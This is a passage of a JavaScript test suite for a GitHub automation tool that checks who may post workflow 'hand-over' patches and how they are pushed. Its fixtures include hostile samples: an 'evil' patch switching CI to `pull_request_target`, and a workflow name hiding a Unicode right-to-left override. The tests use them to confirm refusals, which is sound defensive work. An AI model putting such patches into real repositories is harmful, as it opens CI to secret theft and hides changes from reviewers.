  assert.deepEqual(appVerdict({ repository: {}, organization: { PENDULUM_APP_ID: "42" } }).app, { id: 42, source: "organization" });
});

test("#1926: an unreadable repository variable cannot authorize an organization App", () => {
  assert.throws(() => appVerdict({ repository: null, organization: { PENDULUM_APP_ID: "42" } }), { refusal: true, appProblem: "unreadable" });
});

test("#1926: a malformed repository value cannot fall through to the organization", () => {
  assert.throws(() => appVerdict({ repository: { PENDULUM_APP_ID: "42x" }, organization: { PENDULUM_APP_ID: "42" } }), { refusal: true, appProblem: "invalid" });
});

test("#1926: without either variable the comment supplies no identity", () => {
  assert.throws(() => appVerdict({ repository: {}, organization: {} }), { refusal: true, appProblem: "unset" });
});

test("#1926: the local App takes precedence over the variable", () => {
  assert.deepEqual(appVerdict({ localAppId: "42", repository: { PENDULUM_APP_ID: "99" } }).app, { id: 42, source: "PENDULUM_LOCAL_APP_ID" });
});

/**
 * handoverVerdict on GitHub's data, as trustedHandover asks it, a permission read only when the verdict needs it:
 * `permissions`, login to permission (absent: none), or "broken" for a read that failed; `read` lists the logins read.
 */
const verdict = ({ timeline, comments, permissions = {} }, appId = "42", read = []) => {
  const known = new Map();
  for (;;) {
    const v = handoverVerdict({ issue: 7, repoFull: "acme/app", events: timeline, comments, permissions: known, appId, repository: {}, organization: {} });
    if (!v.need) return v;
    read.push(v.need);
    known.set(v.need, permissions[v.need] === "broken" ? new Error("Server Error") : (permissions[v.need] ?? null));
  }
};

test("the named App can post the hand-over the operator labelled", () => {
  const patch = "diff --git a/ci.yml b/ci.yml\n";
  const comments = [posted(2, `${APP.slug}[bot]`, patch, APP)];
  assert.equal(verdict({ timeline: [labeled("dev")], comments }).patch, patch);
});

test("hand-over: `pendulum handover` shows the trusted hand-over and touches no working tree, index or HEAD; `--push` pushes a commit built off the tree, only of the diff shown, and opens its PR", async () => {
  const r = repos();
  const ok = await (await openBox(r)).handover(r.patch);
  // Anyone can paste the marker: a stranger's comment, with another change, is never read.
  const trusted = verdict({ timeline: [labeled(`${APP.slug}[bot]`)], comments: [posted(1, "stranger", ci("on: push", "on: pull_request_target")), posted(2, `${APP.slug}[bot]`, ok.patch, APP)] });
  assert.deepEqual(trusted, { patch: ok.patch, app: { id: 42, source: "--app" }, who: "the Pendulum App acme-pendulum[bot] (id 42)", url: "https://github.test/acme/app/issues/7#issuecomment-2", at: null });
  const person = join(r.root, "person");
  execFileSync("git", ["clone", "-q", r.origin, person], { env });
  writeFileSync(join(person, "app.txt"), "the person's own edit\n");
  const apply = (push = false, t = trusted) => applyHandover({ dir: person, issue: 7, repoFull: "acme/app", trusted: t, defaultBranch: "main", protectedList: PENDULUM_PROTECTED, push, env });
  const state = () => [git(person, "rev-parse", "HEAD"), git(person, "symbolic-ref", "HEAD"), git(person, "status", "--porcelain"), git(person, "ls-files", "-s")];
  const before = state();
  assert.match((await apply(true)).why, /run `pendulum handover 7` first and read the change it shows; nothing was pushed/);
  const first = await apply();
  assert.equal(first.why, undefined, first.why);
  assert.equal(first.shown, ok.patch);
  assert.deepEqual(state(), before, "the working tree, the index and HEAD as they were");
  assert.equal(existsSync(join(person, ".github", "workflows", "release.yml")), false);
  // A hand-over that changed after the read is refused.
  const other = { ...trusted, patch: ci("on: push", "on: [push, workflow_dispatch]") };
  assert.match((await apply(true, other)).why, /is not the diff shown .*; nothing was pushed\. Run `pendulum handover 7` again and read it/);
  const { steps, why, commit } = await apply(true);
  assert.equal(why, undefined, why);
  assert.deepEqual(state(), before, "--push builds its commit off the tree too");
  // Each value one argument (no shell); the body names the Objective without closing it.
  const title = "#7: the change Pendulum handed over";
  assert.deepEqual(steps, [
    ["git", ["-C", person, "push", "origin", `${commit}:refs/heads/pendulum-handover/7`]],
    ["gh", ["pr", "create", "--repo", "acme/app", "--base", "main", "--head", "pendulum-handover/7", "--title", title, "--body", handoverPrBody({ issue: 7, url: trusted.url, defaultBranch: "main", base: git(r.origin, "rev-parse", "main") })]],
  ]);
  assert.equal(git(person, "log", "-1", "--format=%P %s", commit), `${git(r.origin, "rev-parse", "main")} ${title}`);
  execFileSync(steps[0][0], steps[0][1], { env });
  assert.equal(git(r.origin, "diff", "--full-index", "main", "pendulum-handover/7"), ok.patch.trimEnd(), "the remote branch holds exactly the hand-over");
  // The PR step failed: --push again finds this hand-over's commit there and only opens the PR.
  const pushed = git(r.origin, "rev-parse", "pendulum-handover/7");
  const again = await apply(true);
  assert.equal(again.why, undefined, again.why);
  assert.equal(again.commit, pushed);
  assert.deepEqual(again.steps, [steps[1]]);
  // A stale branch with anything else is refused in words, a decoy ref whose name ends in the branch's ignored.
  git(r.origin, "update-ref", "refs/heads/a/refs/heads/pendulum-handover/7", pushed);
  git(r.origin, "update-ref", "refs/heads/pendulum-handover/7", git(r.origin, "rev-parse", "main"));
  assert.match((await apply(true)).why, /^pendulum-handover\/7 is already on origin with another change; delete it, .*; nothing was pushed$/);
  assert.equal(gitFailure("To github.com:acme/app.git\n ! [rejected]        abc -> pendulum-handover/7 (non-fast-forward)\nerror: failed to push some refs\nhint: Updates were rejected\n"), "! [rejected]        abc -> pendulum-handover/7 (non-fast-forward)");
  assert.equal(gitFailure("fatal: could not read from remote repository\n"), "fatal: could not read from remote repository");
  // #965: a rerun after a --push that opened the PR: GitHub lists it open for the branch (GET pulls?head=, a plain value
  // here), and that is the PR, not a failure to retry; gh's words never decide.
  const url = "https://github.test/acme/app/pull/12";
  assert.deepEqual(prCreated({ code: 0, stdout: `${url}\n`, stderr: "" }), { url });
  assert.deepEqual(prCreated({ code: 1, stdout: "", stderr: "reworded by gh\n" }, [{ number: 12, html_url: url }]), { url, already: true });
  assert.deepEqual(prCreated({ code: 1, stdout: "", stderr: `a pull request for branch "pendulum-handover/7" into branch "main" already exists:\n${url}\n` }, []), { why: url });
  const body = handoverPrBody({ issue: 7, url: trusted.url });
  assert.match(body, /^Refs #7\n/);
  assert.doesNotMatch(body, /\b(close[sd]?|fix(e[sd])?|resolve[sd]?) #7/i, "the Objective's own PR closes it");
  assert.match(body, /hand-over comment: https:\/\/github\.test\/acme\/app\/issues\/7#issuecomment-2/);
  assert.match(body, /reviewed the change before pushing it/);
});

test("#1729: a stage built ahead compares the branch's workflow settings with the default branch's own head, never with the blocker's head it is built on", async () => {
  const root = mkdtempSync(join(tmpdir(), "pendulum-ahead-settings-"));
  const [origin, work, wf] = [join(root, "origin.git"), join(root, "work"), ".github/workflows/pendulum.yml"];
  const file = (validation, setup = "make ready") => `env:\n  PENDULUM_SETUP: ${setup}\n  PENDULUM_VALIDATION: ${validation}\njobs: {}\n`;
  const commit = (to, path, text) => {
    writeFileSync(join(work, path), text);
    git(work, "add", ".");
    git(work, "commit", "-q", "-m", to);
    git(work, "push", "-q", "origin", `HEAD:${to}`);
    return git(origin, "rev-parse", to);
  };
  execFileSync("git", ["init", "-q", "--bare", "-b", "main", origin]);
  execFileSync("git", ["clone", "-q", origin, work], { env });
  mkdirSync(join(work, ".github", "workflows"), { recursive: true });
  // The blocker's unmerged head sets another validation; the Objective's branch starts there.
  const [main, on, head] = [commit("main", wf, file("bash check.sh")), commit("pendulum/3", wf, file("true", "make other")), commit("pendulum/7", "own.txt", "own\n")];
  // The job ran the blocker's workflow file (`workflowSha`), so its env carries that file's setup.
  const inputs = { setup: "make other", validation: ["true"], validationRun: ["true"], budgetCommand: "", regenerate: "", commandSources: {} };
  const s = await branchSettings(inputs, { base: on, trunk: main, expected: () => head, fetchCommit: async () => true, guardAlso: () => {}, git: (args) => exec("git", ["-C", origin, ...args], { env }) }, { event: "pull_request", workflowSha: on });
  // Read against the blocker's head, each would pass as the default branch's own: its setup would run as the runner.
  assert.deepEqual([s.taken, inputs.defaultCommands.setup, inputs.defaultCommands.validation], [["PENDULUM_VALIDATION"], "make ready", ["bash check.sh"]]);
});

test("#1451: while the Objective's PR is open, `pendulum handover --push` commits the hand-over onto that PR's branch, never the default branch, and the validation its pendulum.yml sets there is that Objective's stages'", async () => {
  const root = mkdtempSync(join(tmpdir(), "pendulum-handover-"));
  const origin = join(root, "origin.git");
  const work = join(root, "work");
  const wf = ".github/workflows/pendulum.yml";
  const file = (validation) => `env:\n  PENDULUM_VALIDATION: ${validation}\njobs: {}\n`;
  execFileSync("git", ["init", "-q", "--bare", "-b", "main", origin]);
  execFileSync("git", ["clone", "-q", origin, work], { env });
  mkdirSync(join(work, ".github", "workflows"), { recursive: true });
  writeFileSync(join(work, wf), file("bash check.sh"));
  git(work, "add", ".");
  git(work, "commit", "-q", "-m", "base");
  git(work, "push", "-q", "origin", "HEAD:main");
  // Pendulum's work on the Objective's branch, and the hand-over its PR's own checks need.
  writeFileSync(join(work, "package.json"), "{}\n");
  git(work, "add", ".");
  git(work, "commit", "-q", "-m", "work");
  git(work, "push", "-q", "origin", "HEAD:pendulum/7");
  writeFileSync(join(work, wf), file("pnpm check"));
  const patch = execFileSync("git", ["-C", work, "diff", "--full-index", "HEAD", "--", wf], { encoding: "utf8", env });
  const [main, branchHead] = [git(origin, "rev-parse", "main"), git(origin, "rev-parse", "pendulum/7")];
  const order = handoverOrder([{ number: 40, state: "open", merged_at: null, created_at: "2026-12-18T10:00:00Z", body: "" }], 7);
  assert.deepEqual(order, { push: true, pr: 40, onto: "pendulum/7" });
  const person = join(root, "person");
  execFileSync("git", ["clone", "-q", origin, person], { env });
  const apply = (push) => applyHandover({ dir: person, issue: 7, repoFull: "acme/app", trusted: { patch, who: "t", url: "" }, defaultBranch: "main", protectedList: PENDULUM_PROTECTED, push, order, env });
  // What a stage reads: the branch as GitHub has it, against where it left the default branch.
  const stage = async () => {
    const inputs = { validation: ["bash check.sh"], validationRun: ["bash check.sh"], budgetCommand: "", regenerate: "", commandSources: {} };
    const taken = (await branchSettings(inputs, { base: main, trunk: main, expected: () => git(origin, "rev-parse", "pendulum/7"), git: (args) => exec("git", ["-C", origin, ...args], { env }) })).taken;
    return [taken, inputs.validationRun];
  };
  assert.deepEqual(await stage(), [[], ["bash check.sh"]], "Pendulum's own commits choose no validation");
  assert.equal((await apply(false)).shown, patch);
  const { steps, commit, onto, why } = await apply(true);
  assert.equal(why, undefined, why);
  assert.deepEqual([onto, steps], ["pendulum/7", [["git", ["-C", person, "push", "origin", `${commit}:refs/heads/pendulum/7`]]]], "one push onto the PR's branch, no pull request of its own");
  execFileSync(steps[0][0], steps[0][1], { env });
  assert.deepEqual([git(origin, "rev-parse", "pendulum/7^"), git(origin, "rev-parse", "main"), git(origin, "show", `pendulum/7:${wf}`)], [branchHead, main, file("pnpm check").trimEnd()]);
  assert.deepEqual(await stage(), [["PENDULUM_VALIDATION"], ["pnpm check"]]);
});

test("#1481: off local mode, a stage's setup is decided by the workflow file its job ran from: one not the default branch's head's (the PR's own, on a pull_request job, whether or not the stage's branch changes it) runs the default branch's head's setup, guarded, with the default branch's commands recorded; a default branch's setup only a runner reads Blocks such a job, and a job run from the default branch's file runs its own", async () => {
  const root = mkdtempSync(join(tmpdir(), "pendulum-handover-"));
  const origin = join(root, "origin.git");
  const work = join(root, "work");
  const wf = ".github/workflows/pendulum.yml";
  const file = (setup, validation) => `env:\n  PENDULUM_SETUP: ${setup}\n  PENDULUM_VALIDATION: ${validation}\njobs: {}\n`;
  execFileSync("git", ["init", "-q", "--bare", "-b", "main", origin]);
  execFileSync("git", ["clone", "-q", origin, work], { env });
  mkdirSync(join(work, ".github", "workflows"), { recursive: true });
  writeFileSync(join(work, wf), file("bash tools/setup.sh", "bash check.sh"));
  git(work, "add", ".");
  git(work, "commit", "-q", "-m", "base");
  git(work, "push", "-q", "origin", "HEAD:main", "HEAD:pendulum/8");
  writeFileSync(join(work, wf), file("pnpm install", "pnpm check"));
  git(work, "commit", "-q", "-am", "a person's hand-over");
  git(work, "push", "-q", "origin", "HEAD:pendulum/7");
  const rev = (ref) => git(origin, "rev-parse", ref);
  const prFile = rev("pendulum/7");
  const guarded = [];
  const outbox = (branch) => ({ base: rev("main"), trunk: rev("main"), expected: () => rev(branch), git: (args) => exec("git", ["-C", origin, ...args], { env }), fetchCommit: async () => true, guardAlso: (g) => guarded.push(g.setup) });
  const stage = async (branch, event, workflowSha) => {
    const inputs = { setup: "pnpm install", install: "auto", validation: ["pnpm check"], validationRun: ["pnpm check"], budgetCommand: "", regenerate: "", commandSources: {} };
    const s = await branchSettings(inputs, outbox(branch), { event, workflowSha });
    return { s, inputs, block: s.block ? { cause: s.block.cause, code: s.block.code } : null };
  };
  // The Objective's PR's own job: its branch changes the setup and the validation.
  const pr = await stage("pendulum/7", "pull_request", prFile);
  assert.deepEqual([pr.s.taken, pr.s.unrun], [["PENDULUM_VALIDATION"], ["PENDULUM_SETUP"]]);
  assert.deepEqual([pr.inputs.setup, pr.inputs.validationRun, guarded], ["bash tools/setup.sh", ["pnpm check"], ["bash tools/setup.sh"]]);
  assert.deepEqual(pr.inputs.defaultCommands, { setup: "bash tools/setup.sh", install: "auto", validation: ["bash check.sh"] });
  // Another Objective's work job, started by the dispatcher of PR 7's event: its branch leaves the file alone.
  const other = await stage("pendulum/8", "pull_request", prFile);
  assert.deepEqual([other.s.taken, other.inputs.setup, other.block], [[], "bash tools/setup.sh", null]);
  // The default branch's head sets the setup in a job's env, which only a runner reads.
  git(work, "checkout", "-q", "HEAD~1");
  writeFileSync(join(work, wf), "env:\n  PENDULUM_VALIDATION: bash check.sh\njobs:\n  review:\n    env:\n      PENDULUM_SETUP: bash tools/setup.sh\n");
  git(work, "commit", "-q", "-am", "setup in the job");
  git(work, "push", "-q", "origin", "HEAD:main");
  const [blocked, fallback, own] = await Promise.all([stage("pendulum/8", "pull_request", prFile), stage("pendulum/8", "pull_request", ""), stage("pendulum/7", "workflow_dispatch", rev("main"))]);
  assert.deepEqual([blocked.block, blocked.inputs.setup, fallback.block], [{ cause: "setup", code: "default-setup-unread" }, "pnpm install", { cause: "setup", code: "default-setup-unread" }]);
  assert.deepEqual([own.block, own.inputs.setup], [null, "pnpm install"]);
});

test("#1455: a stage's first red, before its hand-over directory is laid, reads a failed check whose workflow file the posted hand-over changes as waiting for it; the pass's Question stands with the hand-over's commands, and with none standing the Block names them", async () => {
  const r = repos();
  const box = await openBox(r);
  const workflows = [{ check: "checks", file: ".github/workflows/ci.yml" }, { check: "lint", file: ".github/workflows/lint.yml" }];
  // The stage's own reading of its hand-over is none until a pass renders $PENDULUM_HANDOVER (handoff.mjs handoverBuilt),
  // which comes after the first red: what waits is read from the posted patch against the branch alone.
  const unlaid = handoverChecker(async () => undefined, box, () => null, async () => null);
  const awaits = await handoverAwaited({ workflows, posted: r.patch, outbox: box });
  assert.deepEqual([await unlaid.toValidate(), awaits], [null, [workflows[0]]]);
  // Once a person has pushed it onto the branch, nothing waits.
  execFileSync("git", ["-C", r.work, "apply", "--index"], { input: r.patch, env });
  git(r.work, "commit", "-q", "-m", "the hand-over");
  git(r.work, "push", "-q", "origin", "HEAD:pendulum/7");
  assert.deepEqual(await handoverAwaited({ workflows, posted: r.patch, outbox: await openBox(r) }), []);
  const way = awaitedWay(7, awaits);
  const sha = "9".repeat(40);
  assert.equal(fixClosingText({ awaits, issue: 7 }).includes(awaitedAsk(7, awaits)), true);
  // The pass asked: the Question that stands carries Pendulum's way on; a record a rebase or the question check
  // replaced leaves the Block, with the same way on.
  const asks = JSON.stringify({ exit: "question", reason: "", questions: ["the checks wait for the hand-over: push it?"] });
  const end = awaitedQuestion({ issue: 7, awaits, sha, exitNow: asks });
  const exit = (record) => awaitedExit({ passes: 1, green: false, ...end }, (v) => decideExit({ harness: { ok: true }, pr: { exists: true, draft: true, body: "" }, commits: 1, validation: exitValidation(v), record }));
  const [asked, replaced] = [exit(parseExitRecord(asks)), exit({ exit: "delivered", reason: "", questions: [] })];
  assert.deepEqual([asked.exit, asked.reason.endsWith(way), replaced.exit, replaced.reason === end.unchanged.reason, end.unchanged.reason.endsWith(way)], ["question", true, "blocked", true, true]);
  // No Question of this pass's: the loop's own path, whose Block names the hand-over instead of the branch's remedy.
  assert.deepEqual([awaitedQuestion({ issue: 7, awaits, sha, exitBefore: asks, exitNow: asks }), unchangedBlock({ sha, red: true, fresh: true }, "", way).reason.endsWith(way), unchangedBlock({ sha, red: true }).reason.endsWith(way)], [null, true, false]);
  // At plan time a proof that needs the handed-over change is offered the hand-over, not a required check.
  const unrun = (needs) => ({ entry: "1", text: "x", why: "unrun", proof: { entry: "1", by: "unrun", command: "npm run e2e", needs } });
  const facts = proofFacts({ validation: ["npm test"], ciChecks: ["checks"], withChecks: true, issue: 7 });
  assert.deepEqual([proofWays([unrun("protected-path")], facts), proofWays([unrun("unreachable")], facts)], [{ check: false, handover: true }, { check: true, handover: false }]);
});

function stageRepo() {
  const root = mkdtempSync(join(tmpdir(), "pendulum-handover-"));
  const origin = join(root, "origin.git");
  const work = join(root, "work");
  execFileSync("git", ["init", "-q", "--bare", "-b", "main", origin]);
  execFileSync("git", ["clone", "-q", origin, work], { env });
  const commit = (file, text, msg) => {
    put(work, file, text);
    git(work, "add", ".");
    git(work, "commit", "-q", "-m", msg);
    return git(work, "rev-parse", "HEAD");
  };
  return { work, commit };
}

test("stageChanges counts an older CODEOWNERS when main and HEAD have two merge bases", async () => {
  const { work, commit } = stageRepo();
  const owners = ".github/CODEOWNERS";
  const base = commit(owners, "* @old\n", "base");
  const start = commit(owners, "* @new\n", "harden owners");
  git(work, "checkout", "-q", "-b", "side", base);
  const side = commit("app", "side\n", "side");
  git(work, "merge", "-q", "--no-edit", start);
  git(work, "push", "-q", "origin", "HEAD:main");
  git(work, "checkout", "-q", "--detach", start);
  git(work, "merge", "-q", "--no-commit", side);
  commit(owners, "* @old\n", "keep the side branch's owners");
  assert.deepEqual(await stageChanges(work, start, env), [owners, "app"]);
  assert.equal(await serverBase(work, env), null);
});

test("stageChanges counts undoing a hand-over without merging main", async () => {
  const { work, commit } = stageRepo();
  const wf = ".github/workflows/ci.yml";
  commit(wf, "on: push\n", "base");
  git(work, "push", "-q", "origin", "HEAD:main");
  const start = commit(wf, "on: pull_request\n", "hand-over");
  commit(wf, "on: push\n", "undo the hand-over");
  assert.deepEqual(await stageChanges(work, start, env), [wf]);
});

test("stageChanges counts a branch edit carried into workflows by main's rename", async () => {
  const { work, commit } = stageRepo();
  const old = "ci/ci.yml";
  const wf = ".github/workflows/ci.yml";
  const base = commit(old, "on: push\n", "base");
  const start = commit(old, "on: pull_request\n", "earlier stage");
  git(work, "checkout", "-q", "-b", "main-side", base);
  git(work, "rm", "-q", old);
  const main = commit(wf, "on: push\n", "move into workflows");
  git(work, "push", "-q", "origin", "HEAD:main");
  git(work, "checkout", "-q", "--detach", start);
  git(work, "merge", "-q", "--no-edit", main);
  assert.deepEqual(await stageChanges(work, start, env), [wf]);
});

test("#1451: stageChanges counts a hand-resolved workflow but leaves out a cleanly merged one beside a conflict", async () => {
  const { work, commit } = stageRepo();
  const wf = ".github/workflows/ci.yml";
  const lines = (first, last) => `${first}\n${"#\n".repeat(8)}${last}\n`;
  put(work, "app", "base\0");
  const base = commit(wf, lines("name: ci", "on: push"), "base");
  git(work, "push", "-q", "origin", "HEAD:main");
  // The person's hand-over on the branch (the stage's start), then the default branch's own change to the same file.
  put(work, "app", "branch\0");
  const start = commit(wf, lines("name: ci", "on: [push, pull_request]"), "the hand-over");
  git(work, "checkout", "-q", "-b", "main-side", base);
  put(work, "app", { text: "main\0", x: true });
  commit(wf, lines("name: checks", "on: push"), "main");
  git(work, "push", "-q", "origin", "HEAD:main");
  git(work, "checkout", "-q", "--detach", start);
  assert.throws(() => git(work, "merge", "-q", "--no-edit", "main-side"), { status: 1 });
  // Accept git's conflicted binary as it stands: the branch's bytes with main's mode.
  git(work, "add", "app");
  git(work, "commit", "-q", "-m", "resolve app");
  assert.equal(readFileSync(join(work, wf), "utf8"), lines("name: checks", "on: [push, pull_request]"));
  assert.deepEqual(await stageChanges(work, start, env), ["app"]);
  commit(wf, lines("name: checks", "on: workflow_dispatch"), "the stage's own edit");
  assert.deepEqual(await stageChanges(work, start, env), [wf, "app"]);
  // A delete against main's edit conflicts on the workflow itself.
  git(work, "checkout", "-q", "--detach", base);
  git(work, "rm", "-q", wf);
  git(work, "commit", "-q", "-m", "the person deletes it");
  const deleted = git(work, "rev-parse", "HEAD");
  assert.throws(() => git(work, "merge", "-q", "--no-edit", "main-side"), { status: 1 });
  commit(wf, lines("name: checks", "on: workflow_dispatch"), "resolve the workflow by hand");
  assert.deepEqual(await stageChanges(work, deleted, env), [wf]);
  git(work, "checkout", "main-side", "--", wf);
  git(work, "commit", "-q", "-m", "take main's workflow");
  assert.deepEqual(await stageChanges(work, deleted, env), []);
});

test("hand-over: `pendulum handover` trusts only the named Pendulum App or someone who can write; a triager, another bot and an unreadable permission are refused", async () => {
  const r = repos();
  const ok = await (await openBox(r)).handover(r.patch);
  const evil = ci("on: push", "on: pull_request_target");
  const pendulumComment = posted(2, `${APP.slug}[bot]`, ok.patch, APP);
  const refused = (c, appId) => {
    try {
      verdict(c, appId);
    } catch (e) {
      assert.equal(e.refusal, true);
      return e.message;
    }
    assert.fail("trusted");
  };
  const refusals = [
    // B: no Pendulum hand-over at all; a triager labels and comments.
    [{ timeline: [labeled("triager")], comments: [posted(3, "triager", evil)], permissions: { triager: "read" } }, /triager, who wrote the hand-over comment, cannot write to acme\/app \(read\)/],
    // Another App labels and comments: named only as not your Pendulum App, its id never offered.
    [{ timeline: [labeled("other-bot[bot]")], comments: [posted(4, "other-bot[bot]", evil, { id: 99, slug: "other-bot" })] }, /from the GitHub App other-bot, not your Pendulum App \(id 42\)/],
    // The job token: refused outright, even when its App id is the one named.
    [{ timeline: [labeled("github-actions[bot]")], comments: [posted(8, "github-actions[bot]", evil, { id: 15368, slug: "github-actions" })] }, /github-actions\[bot\]'s, which any workflow can post as/, "15368"],
    // Through the named App's id, but not by its bot.
    [{ timeline: [labeled("someone[bot]")], comments: [posted(9, "someone[bot]", evil, APP)] }, /came through your Pendulum App \(id 42\), but its author someone\[bot\] is not that App's bot/],
    // A bot account with no App on its comment, even one GitHub says can write.
    [{ timeline: [labeled("machine[bot]")], comments: [posted(10, "machine[bot]", evil, null, "Bot")], permissions: { "machine[bot]": "write" } }, /machine\[bot\]'s, a bot that is not the Pendulum App you named/],
    // A writer's comment whose permission cannot be read: no fallback.
    [{ timeline: [labeled("maintainer")], comments: [posted(5, "maintainer", ok.patch)], permissions: { maintainer: "broken" } }, /maintainer's permission on acme\/app could not be read/],
    [{ timeline: [labeled("stranger")], comments: [posted(6, "stranger", evil)] }, /stranger, who wrote the hand-over comment, cannot write to acme\/app \(no access\)/],
    // A comment by someone who never applied the label is not a candidate.
    [{ timeline: [labeled("triager")], comments: [posted(5, "maintainer", ok.patch)], permissions: { maintainer: "write", triager: "read" } }, /has no hand-over comment from anyone who applied pendulum:handover/],
    [{ timeline: [], comments: [pendulumComment] }, /carries no hand-over \(nobody applied pendulum:handover\)/],
  ];
  for (const [c, why, appId] of refusals) assert.match(refused(c, appId), why);
  // The Pendulum App's comment with no id named: not verified, and the comment's own App id is never offered as the value.
  const unnamed = refused({ timeline: [labeled(`${APP.slug}[bot]`)], comments: [pendulumComment] }, "");
  assert.match(unnamed, /--app ID/);
  assert.doesNotMatch(unnamed, /42/);
  // A trusted comment's patch is checked again in the person's clone: one with a control character changes nothing there.
  const person = join(r.root, "person");
  execFileSync("git", ["clone", "-q", r.origin, person], { env });
  const bidi = verdict({ timeline: [labeled(`${APP.slug}[bot]`)], comments: [posted(7, `${APP.slug}[bot]`, r.patch.replace("name: release", "name: re\u202elease"), APP)] });
  assert.match((await applyHandover({ dir: person, issue: 7, repoFull: "acme/app", trusted: bidi, defaultBranch: "main", protectedList: PENDULUM_PROTECTED, env })).why, /control or format character .*; nothing was changed here/);
  assert.equal(git(person, "symbolic-ref", "--short", "HEAD"), "main");
  // Passing: someone who can write, by the permission GitHub gives now.
  assert.equal(verdict({ timeline: [labeled("maintainer")], comments: [posted(5, "maintainer", ok.patch)], permissions: { maintainer: "write" } }, "").who, "maintainer (write permission)");
  // A: Pendulum's hand-over is there; a triager relabels and posts their own, newer comment. It is skipped, never a lock-out.
  const read = [];
  const kept = verdict({ timeline: [labeled(`${APP.slug}[bot]`), labeled("triager", "2031-03-02T02:00:00Z", "unlabeled"), labeled("triager", "2031-03-02T02:01:00Z"), labeled("maintainer")], comments: [posted(5, "maintainer", ok.patch), pendulumComment, posted(3, "triager", evil)], permissions: { triager: "read", maintainer: "write" } }, "42", read);
  assert.deepEqual([kept.who, kept.patch], ["the Pendulum App acme-pendulum[bot] (id 42)", ok.patch]);
  assert.deepEqual(read, ["triager"], "a permission is read only when the verdict reaches its comment: none past the first trusted one");
  // An unreadable permission ends the verdict there: no older comment's permission is read.
  const stopped = [];
  assert.throws(() => verdict({ timeline: [labeled("maintainer"), labeled("writer")], comments: [posted(6, "writer", ok.patch), posted(5, "maintainer", ok.patch)], permissions: { maintainer: "broken", writer: "write" } }, "42", stopped), /maintainer's permission on acme\/app could not be read/);
  assert.deepEqual(stopped, ["maintainer"]);
});
